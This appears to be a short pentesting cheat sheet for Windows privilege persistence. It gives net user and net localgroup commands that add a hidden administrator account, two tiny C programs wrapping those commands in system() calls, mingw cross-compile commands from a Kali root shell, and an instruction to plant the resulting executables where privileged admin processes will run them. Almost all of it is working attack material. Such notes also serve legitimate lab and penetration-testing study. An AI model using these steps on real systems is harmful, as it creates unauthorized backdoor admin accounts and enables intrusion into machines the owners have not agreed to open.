## Notes
* Already had admin privilege

## 1. Check if has admin privilege
* net user newuser newpass /add
* mkdir C:\test

## 2A. If having a SYSTEM SHELL
* net user newuser newpass /add
* net localgroup administrators newuser /add

## 2B. If has no SYSTEM Shell, to trick the admin processes to add admin user
### Add newuser with newpass
vim addnewuser.c
* `#include <stdlib.h> /* system, NULL, EXIT_FAILURE */`
* `int main ()`
* `{`
* `int i;`
* `i=system ("net user newuser newpass /add");`
* `return 0;`
* `}`

### Add newuser to admin group
vim addusertoAdmin.c
* `#include <stdlib.h> /* system, NULL, EXIT_FAILURE */`
* `int main ()`
* `{`
* `int i;`
* `i=system ("net localgroup administrators newuser /add");`
* `return 0;`
* `}`

### Compile to exe
Add new user
* Windows 64-bit target: root@kali:~# i686-w64-mingw32-gcc -o addnewuser.exe addnewuser.c
* Windows 32-bit target: root@kali:~# i686-w64-mingw32-gcc -o addnewuser.exe addnewuser.c -lws2_32

Add user to admin
* Windows 64-bit target: root@kali:~# i686-w64-mingw32-gcc -o addusertoAdmin.exe addusertoAdmin.c
* Windows 32-bit target: root@kali:~# i686-w64-mingw32-gcc -o addusertoAdmin.exe addusertoAdmin.c -lws2_32

### Put the exe files to admin proccesses
To leverage the admin processes to run these exe files.
